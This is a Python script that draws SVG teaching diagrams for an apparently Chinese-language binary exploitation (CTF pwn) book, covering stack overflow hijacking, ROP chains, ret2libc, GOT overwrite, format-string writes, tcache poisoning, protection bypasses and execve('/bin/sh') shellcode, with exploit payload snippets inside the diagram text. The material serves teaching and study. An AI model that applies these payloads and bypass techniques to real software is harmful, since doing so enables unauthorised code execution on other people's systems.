# -*- coding: utf-8 -*-
"""第三部分图示生成器"""
import os, sys
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from svgkit import Canvas, C, MONO

OUT = os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "book", "images")
os.makedirs(OUT, exist_ok=True)
def p(n): return os.path.join(OUT, n)


def d20():
    c = Canvas(960, 620, title="控制流劫持")
    c.title("栈溢出 → 控制流劫持：漏洞如何变成攻击", y=34, size=18)

    c.label(40, 92, "① 触发溢出的输入", size=14, weight="700", anchor="start")
    c.codeblock(40, 104, 400, [
        "payload = b'A' * 64",
        "payload += p64(saved_rbp)",
        "payload += p64(0x401236)   # 目标地址",
        "read(0, buf, len(payload))",
    ], size=12, lh=18)

    c.label(520, 92, "② 覆盖后的栈", size=14, weight="700", anchor="start")
    x, y = 520, 106
    for name, hh, bg, fg in [
        ("0x401236  ← 目标地址", 40, C["greenbg"], C["green"]),
        ("0x41414141  ← saved rbp", 40, C["amberbg"], C["amber"]),
        ("'A'*64  ← buf", 54, C["redbg"], C["red"]),
        ("rsp", 30, C["slatebg"], C["slate"]),
    ]:
        c.box(x, y, 400, hh, name, fill=bg, stroke=fg, size=12.5, radius=7)
        y += hh + 6

    c.label(40, 260, "③ ret 指令把控制权交出去", size=14, weight="700", anchor="start")
    c.codeblock(40, 272, 400, [
        "0x401256 <vuln+0x30>:",
        "    leave",
        "    ret            ; pop rip ← 从栈上取我们的地址",
        "                ; → rip = 0x401236（任意代码 / ROP 链）",
    ], size=12, lh=18)

    c.panel(520, 272, 400, 118, "三种「劫持目标」")
    c.text(536, 310, "① 直接跳到 shellcode（需 NX 关闭）", size=12, anchor="start", fill=C["ink"])
    c.text(536, 334, "② 跳到 ROP 链（gadget 串联调用）", size=12, anchor="start", fill=C["ink"])
    c.text(536, 358, "③ 跳到 libc 函数（ret2libc）", size=12, anchor="start", fill=C["ink"])
    c.text(536, 378, "④ 跳到 one_gadget（约束需满足）", size=12, anchor="start", fill=C["ink"])

    c.note(40, 420, 880, [
        "核心只有一句话：攻击者用一次越界写，把「程序下一步执行哪条指令」变成自己指定的值。",
        "现代系统给这一步加了三道锁：Stack Canary（检测破坏）、ASLR+PIE（地址随机）、NX（禁止执行栈数据）。",
        "因此真实利用往往不是「跳过去」，而是「先泄露地址，再精确跳转」。",
    ], kind="danger", size=11.5)

    c.codeblock(40, 510, 880, [
        "read(0, buf, 1024);   //  ← 唯一的漏洞点：长度未校验",
        "// 只要能控制这 1024 字节的内容与长度，就能控制返回地址",
    ], size=12, lh=18, title="记住这一行")
    c.save(p("20-control-flow-hijack.svg"))


def d21():
    c = Canvas(960, 600, title="ROP 链")
    c.title("ROP：用 ret 把 gadget 串成调用序列", y=34, size=18)
    c.caption(480, 58, "每个 gadget 以 ret 结尾，返回时自动跳到栈上下一个 8 字节", size=12)

    c.codeblock(40, 84, 560, [
        "# 目标：system(\"/bin/sh\")",
        "pop rdi ; ret          # 把 rdi 设为 \"/bin/sh\" 的地址",
        "<地址: 0x400a78>      #   └── 栈上的第一项：\"/bin/sh\" 指针",
        "ret                   # 跳到下一个 gadget",
        "<地址: system@plt>    #   └── 调用 system",
        "ret                   # 结束",
    ], size=12.5, lh=19, title="ROP 链在栈上的样子")

    ax = 640
    c.label(ax, 100, "为什么 ROP 能工作", size=14, weight="700", anchor="start")
    notes = [
        "ret 等价于 pop rip; jmp rip",
        "所以只要栈顶是合法可执行地址，就会被当成代码执行",
        "gadget 通常藏在 libc 或二进制自身（尤其是 .plt 里的跳转）",
        "ROP 不需要注入可执行代码，因此能绕过 NX",
    ]
    yy = 128
    for n in notes:
        c.bullet(ax, yy, n, size=12, bullet_color=C["blue"])
        yy += 26

    c.label(40, 280, "常见 gadget 与它们能做的事", size=14, weight="700", anchor="start")
    rows = [
        ["pop rdi ; ret", "设置第 1 参数", "调用 read/write/system 的第一个参数"],
        ["pop rsi ; ret", "设置第 2 参数", "read(fd, buf, len) 的 buf / len"],
        ["pop rdx ; ret", "设置第 3 参数", "read 的长度参数（常需要 ret2csu 辅助）"],
        ["pop rax ; ret", "设置返回值/系统调用号", "配合 syscall 使用"],
        ["leave ; ret", "mov rsp,rbp; pop rbp; ret", "栈迁移（stack pivot）"],
        ["ret", "纯跳转", "链的衔接，也能用作对齐填充"],
    ]
    c.table(40, 294, 880, [160, 200, 520], rows, head=["gadget", "作用", "典型用途"], size=12, rowh=25,
            mono_cols=(0,))

    c.note(40, 486, 880, [
        "寻找 gadget：ROPgadget --binary ./vuln --only 'pop|ret' 或 ROPgadget --binary ./libc.so.6 --only 'pop|ret'。",
        "在真实 libc 里 pop rdx ; ret 很少直接出现，通常用 ret2csu 的 gadget 间接设置 rdx。",
    ], kind="info", size=11.5)
    c.save(p("21-rop-chain.svg"))


def d22():
    c = Canvas(960, 600, title="ret2libc")
    c.title("ret2libc：泄露 libc 地址后调用 libc 函数", y=34, size=18)

    steps = [
        ("阶段 ①", "泄露 libc 地址", [
            "ROP 链 A：",
            "  pop rdi ; ret",
            "  &puts@GOT",
            "  puts@plt          # 打印 GOT 中的真实地址",
            "  main              # 返回 main 再来一轮",
        ], C["bluebg"], C["blue"]),
        ("阶段 ②", "调用 system", [
            "ROP 链 B：",
            "  pop rdi ; ret",
            "  &\"/bin/sh\"",
            "  system@libc",
            "  exit(0)",
        ], C["greenbg"], C["green"]),
    ]
    x = 40
    for tag, name, lines, bg, fg in steps:
        c.box(x, 84, 420, 46, tag + "：" + name, fill=bg, stroke=fg, size=14.5, radius=8)
        c.codeblock(x, 142, 420, lines, size=12, lh=18)
        x += 460
    c.arrow(452, 300, 490, 300, color=C["slate"], sw=2, lsize=0)

    c.label(40, 340, "地址是怎么算出来的", size=14, weight="700", anchor="start")
    c.codeblock(40, 352, 880, [
        "leaked_puts  = 0x7f3c8a20a5e0      # puts 泄露出来的真实地址",
        "puts_offset   = 0x0a5e0              # 在 libc.so.6 里的偏移",
        "libc_base     = leaked_puts - puts_offset",
        "system        = libc_base + system_offset",
        "binsh         = libc_base + binsh_offset   # \"/bin/sh\" 字符串在 libc 中",
    ], size=12, lh=19, title="换算公式")

    c.note(40, 500, 880, [
        "为什么要分两段？因为 ASLR 让我们在写 payload 时还不知道 libc 基址，",
        "必须先运行一次拿到泄露值，再在第二次交互中发真正的 payload（pwntools 的 interactive() 就是这个流程）。",
        "libc 版本必须与目标一致：先 leak 再用 libc-database 或 pwntools 的 libc 偏移对照。",
    ], kind="warn", size=11.5)
    c.save(p("22-ret2libc.svg"))


def d23():
    c = Canvas(960, 620, title="GOT 与 PLT")
    c.title("PLT / GOT：动态链接与延迟绑定", y=34, size=18)

    c.label(40, 92, "调用一个外部函数时发生了什么", size=14, weight="700", anchor="start")
    c.codeblock(40, 104, 430, [
        "call puts@plt",
        "  → jmp *puts@GOT(%rip)   # 第一次：GOT 里还是 PLT+6",
        "  → push 链接器解析索引",
        "  → jmp PLT[0]            # 跳到动态链接器",
        "  → 解析真实地址并写回 GOT",
        "  → 之后直接 jmp 到 libc 里的 puts",
    ], size=12, lh=18)

    c.label(500, 92, "两张表的关系", size=14, weight="700", anchor="start")
    c.box(500, 104, 420, 92, ".plt", sub=("每个外部函数一个 16 字节桩代码\n"
                                        "前 8 字节：jmp *GOT 项\n后 8 字节：回退地址"),
          fill=C["amberbg"], stroke=C["amber"], size=14, radius=9)
    c.box(500, 210, 420, 92, ".got.plt", sub=("前 3 项：.dynamic、链接器入口、dl_runtime_resolve\n"
                                              "之后：每个外部函数一个地址槽"),
          fill=C["purplebg"], stroke=C["purple"], size=14, radius=9)
    c.arrow(710, 200, 710, 206, color=C["slate"], sw=2, lsize=0)

    c.label(40, 240, "GOT 表项的三种状态", size=14, weight="700", anchor="start")
    rows = [
        ["未解析", "指向 PLT+6（延迟绑定的桩）", "泄露出来的是 libc 内 PLT 地址，不是 puts 本身"],
        ["已解析", "指向 libc 中的真实函数地址", "泄露出来即真实地址，可用于计算 libc_base"],
        ["被改写", "被攻击者覆盖成任意地址", "Full RELRO 下 .got 不可写，这条路被堵死"],
    ]
    c.table(40, 254, 430, [80, 190, 160], rows, head=["状态", "内容", "利用意义"], size=11, rowh=26,
            mono_cols=())

    c.panel(500, 318, 420, 130, "relro 工具与它们的区别")
    c.text(516, 352, "readelf -l ./vuln | grep -i gnu_relro", size=11.5, anchor="start", family=MONO,
           fill=C["ink"])
    c.text(516, 376, "Partial RELRO：.got.plt 可写 → 可做 GOT 覆写", size=11.8, anchor="start",
           fill=C["amber"])
    c.text(516, 400, "Full RELRO：  .got.plt 只读 → GOT 覆写失效", size=11.8, anchor="start",
           fill=C["green"])

    c.note(40, 440, 880, [
        "记住三条结论：① 未调用的函数泄露不出 libc 地址；② 调用过一次后 GOT 里就是真实地址；",
        "③ Full RELRO 让「改 GOT」这条路彻底失效，逼你走泄露 + ret2libc。",
    ], kind="info", size=11.5)

    c.codeblock(40, 520, 880, [
        "$ readelf -r ./vuln | head          # 看重定位表",
        "$ objdump -d -j .plt ./vuln | head  # 看 PLT 桩代码",
    ], size=12, lh=18, title="常用命令")
    c.save(p("23-got-plt.svg"))


def d24():
    c = Canvas(960, 620, title="格式化串任意读写")
    c.title("格式化字符串漏洞的两级利用：先泄露，再写入", y=34, size=18)

    c.panel(40, 84, 420, 150, "第 ① 步：定位偏移")
    c.codeblock(56, 112, 388, [
        "$ ./vuln AAAA%x.%x.%x.%x",
        "AAAA0x41414141",
        "0x1ffffdd40",
        "0x7ffd9c8b3a28",
        "0x1  ← 目标从这里开始",
    ], size=11.5, lh=17)
    c.text(56, 212, "找到使输入原样出现在输出里的那个位置编号 N", size=11.8, anchor="start",
           fill=C["muted"])

    c.panel(500, 84, 420, 150, "第 ② 步：泄露目标地址")
    c.codeblock(516, 112, 388, [
        "%7$p      → 栈上某个指针",
        "%9$p      → GOT 项 / libc 指针",
        "",
        "目标：拿到 .got.plt 的地址（PIE 时）",
        "或 libc 中的真实函数地址",
    ], size=11.5, lh=17)

    c.label(40, 268, "第 ③ 步：用 %n / %hn / %hhn 写内存", size=14, weight="700", anchor="start")
    c.codeblock(40, 280, 880, [
        "%<addr>%<N>c%<n>$hn     # 先打印 N 个字符，再把 N（低 2 字节）写到 addr",
        "%<addr>%<N$c%<n>$hhn    # 只写 1 字节（0x00~0xff）",
        "%<addr>%<N>c%<n>$n      # 写 4 字节",
        "",
        "pwntools 一行搞定：",
        "    payload = fmtstr_payload(offset, {addr: value}, write_size='short')",
    ], size=12, lh=19)

    c.note(40, 470, 880, [
        "写入是「打印多少字符就写多少」：所以要写 0x1234 需要先输出 0x1234 个字符，",
        "这就是 fmtstr_payload 里自动对齐（padding）逻辑的来源。",
        "典型组合拳：泄露 __libc_start_main → 算出 libc_base → 用 %n 改写 __malloc_hook / exit_func 等",
        "（新版本 glibc 已移除 hook，改用 FILE 结构体 vtable 或 atexit 链表技巧）。",
    ], kind="warn", size=11.5)
    c.save(p("24-fmtstr-arbitrary-write.svg"))


def d25():
    c = Canvas(960, 640, title="堆利用链")
    c.title("UAF + tcache poisoning：把堆变成任意写", y=34, size=18)

    c.panel(40, 80, 880, 190, "典型 tcache poisoning 链条")
    x = 60
    steps = [
        ("p = malloc(0x20)", "分配 chunk A", C["slatebg"], C["slate"]),
        ("free(A)", "A 进入 tcache", C["bluebg"], C["blue"]),
        ("再次读写 *p", "UAF：A 仍在 tcache 链表里", C["redbg"], C["red"]),
        ("A->fd = target", "把 tcache 下一项改成目标地址", C["amberbg"], C["amber"]),
        ("malloc(0x20)", "返回 A", C["purplebg"], C["purple"]),
        ("malloc(0x20)", "返回 target！任意写", C["greenbg"], C["green"]),
    ]
    for i, (t, sub, bg, fg) in enumerate(steps):
        c.box(x, 112, 126, 62, t, sub=sub, fill=bg, stroke=fg, size=11.5, radius=8)
        if i < len(steps) - 1:
            c.arrow(x + 128, 143, x + 142, 143, color=C["slate"], sw=1.6, lsize=0)
        x += 144

    c.label(40, 300, "tcache 链表", size=14, weight="700", anchor="start")
    c.box(60, 314, 170, 56, "chunk A\nfd → 0", fill=C["redbg"], stroke=C["red"], size=12.5,
          family=MONO, radius=8)
    c.box(270, 314, 170, 56, "chunk B\nfd → NULL", fill=C["slatebg"], stroke=C["slate"], size=12.5,
          family=MONO, radius=8)
    c.arrow(232, 342, 266, 342, color=C["line"], sw=1.8, lsize=0)
    c.text(250, 330, "next", size=10.5, fill=C["muted"])
    c.box(480, 314, 200, 56, "被篡改的目标地址\n(例如 __free_hook 或 GOT)",
          fill=C["greenbg"], stroke=C["green"], size=12, radius=8)
    c.arrow(442, 342, 476, 342, color=C["green"], sw=1.8, lsize=0, ldy=-14)
    c.text(459, 322, "UAF 写入", size=10.5, fill=C["green"])

    c.panel(40, 392, 880, 122, "其他常见堆利用原语（了解名字即可）")
    rows = [
        ["House of Force", "改写 top chunk 大小，使 malloc 返回任意地址"],
        ["House of Orange", "通过 _IO_FILE vtable 劫持 FILE 结构"],
        ["House of Spirit", "伪造一个位于目标地址的假 chunk"],
        ["House of Einherjar", "利用 prev_size 与堆重叠制造伪造 chunk"],
        ["House of Lore", "伪造链表节点，使 unsorted bin 被错误遍历"],
    ]
    c.table(56, 418, 848, [180, 668], rows, head=["原语", "一句话说明"], size=11.5, rowh=20,
            mono_cols=(0,))

    c.note(40, 534, 880, [
        "现代 glibc（2.32+）加入 tcache key 校验、safe-linking 与 double free 检测，",
        "经典链条需要更多约束；入门阶段先把「UAF → 任意写 → 改写控制数据」这条思路吃透。",
    ], kind="warn", size=11.5)
    c.save(p("25-heap-exploit-chain.svg"))


def d26():
    c = Canvas(960, 620, title="保护机制绕过矩阵")
    c.title("保护机制与对应的绕过思路", y=34, size=18)

    rows = [
        ["Stack Canary", "栈溢出被检测后崩溃", "先泄露 canary（off-by-one/格式化串/UAF），再连同它一起伪造", "★★★"],
        ["NX (DEP)", "栈/堆数据不可执行", "用 ROP / ret2libc 代替注入代码；或 mprotect 改权限后跳 shellcode", "★★"],
        ["ASLR", "栈/堆/libc 基址随机", "泄露一个栈地址 + 一个 libc 地址，相减求基址", "★★★"],
        ["PIE", "二进制自身基址随机", "泄露 main 等函数地址减去固定偏移；或利用固定偏移的 gadget", "★★"],
        ["Full RELRO", ".got.plt 不可写", "改用泄露 + ret2libc，或劫持其他可写指针（__free_hook、栈）", "★★★"],
        ["FORTIFY_SOURCE", "部分 libc 调用自带检查", "绕开被强化的函数，改用 memcpy/自定义逻辑", "★★"],
        ["CET Shadow Stack", "硬件校验返回地址", "做栈迁移/ROP 时保证影子栈同步，或绕开 ret 指令", "★★★★"],
    ]
    c.table(40, 84, 880, [140, 190, 430, 120], rows,
            head=["机制", "阻断了什么", "常见绕过思路", "难度"], size=12, rowh=30, mono_cols=(0,))

    c.note(40, 400, 880, [
        "学习顺序建议：先用 -fno-stack-protector -no-pie -z execstack 关闭全部保护，",
        "把「写返回地址 → 跳转」这件事做对；再逐项打开保护，学习对应的信息泄露技巧。",
        "真实 CTF 题通常只关掉一两项，针对性准备即可。",
    ], kind="info", size=11.5)

    c.codeblock(40, 490, 880, [
        "# 关闭 canary 与 PIE，并让栈可执行（仅用于本地练习）",
        "gcc -fno-stack-protector -no-pie -z execstack -o vuln vuln.c",
        "",
        "# 查看当前二进制的保护状态",
        "checksec --file=./vuln",
    ], size=12, lh=18, title="练习用的编译选项")
    c.save(p("26-bypass-matrix.svg"))


def d27():
    c = Canvas(960, 620, title="shellcode 与 one_gadget")
    c.title("两条「少写 ROP」的捷径", y=34, size=18)

    c.panel(40, 80, 430, 210, "路线 A：自己写 shellcode")
    c.codeblock(56, 108, 398, [
        "$ nasm -f elf64 shellcode.asm -o s.o",
        "$ ld s.o -o shellcode",
        "$ objcopy -O binary shellcode shellcode.bin",
        "",
        "// execve(\"/bin/sh\", NULL, NULL)",
        "xor rsi, rsi",
        "xor rdx, rdx",
        "push rsi",
        "mov rdi, 0x68732f6e69622f",
        "push rdi",
        "mov rdi, rsp",
        "mov al, 59",
        "syscall",
    ], size=11.5, lh=16)

    c.panel(490, 80, 430, 210, "路线 B：one_gadget")
    c.codeblock(506, 108, 398, [
        "$ one_gadget ./libc.so.6",
        "",
        "0x4f2c5 execve(\"/bin/sh\", rsp+0x40, environ)",
        "    constraints: rax == NULL",
        "",
        "0x4f322 execve(\"/bin/sh\", rsp+0x50, environ)",
        "    constraints: [rsp+0x40] == NULL",
        "",
        "0x10a38c execve(\"/bin/sh\", rsp+0x70, environ)",
        "    constraints: [rsp+0x70] == NULL",
    ], size=11.5, lh=16)

    c.label(40, 318, "one_gadget 的约束条件怎么满足", size=14, weight="700", anchor="start")
    c.text(40, 344, "• rax == NULL：返回值为 0 的函数之后（例如 puts 打印成功返回字符数不行，"
                    "但某些 call 之后 rax 恰好为 0），或先 ret2csu 把 rax 清零", size=12,
           anchor="start", fill=C["ink"])
    c.text(40, 368, "• [rsp+0x40] == NULL：调整栈上的 padding 让指定偏移处为零", size=12,
           anchor="start", fill=C["ink"])

    c.note(40, 396, 880, [
        "shellcode 需要栈可执行（NX 关闭）或自己 mprotect 改权限；",
        "one_gadget 需要精确满足约束，并且必须知道 libc 基址（所以通常先泄露）。",
        "两者都属于「减少手写 ROP」的技巧，但理解 ROP 原理才是根本。",
    ], kind="warn", size=11.5)

    c.codeblock(40, 486, 880, [
        "# 典型组合：ret2libc 泄露 + one_gadget 收尾",
        "payload  = b'A'*offset",
        "payload += p64(pop_rdi_ret) + p64(puts_got) + p64(puts_plt) + p64(main)",
        "payload += p64(one_gadget_addr)      # 需要 rax==NULL 等约束成立",
    ], size=12, lh=18, title="组合示例")
    c.save(p("27-shellcode-onegadget.svg"))


if __name__ == "__main__":
    for f in (d20, d21, d22, d23, d24, d25, d26, d27):
        f()
    print("part3 diagrams done")
